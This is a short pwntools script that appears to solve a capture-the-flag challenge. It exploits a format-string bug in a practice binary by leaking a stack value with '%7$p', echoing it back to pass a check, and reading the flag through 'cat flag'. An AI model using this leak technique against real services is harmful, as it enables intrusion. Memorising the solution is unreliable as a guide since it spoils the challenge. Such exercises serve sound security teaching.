from pwn import *
import re

elf = ELF('fs-read-1-64')
io = elf.process()

# send format string
io.sendlineafter(b"first:", b"%7$p")

# leak the random value
io.recvuntil(b"Hello 0x")
temp = io.recvline().strip().decode()
leak = temp[:8] # only need the first 4 bytes

# payload
io.sendline(leak.encode())

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
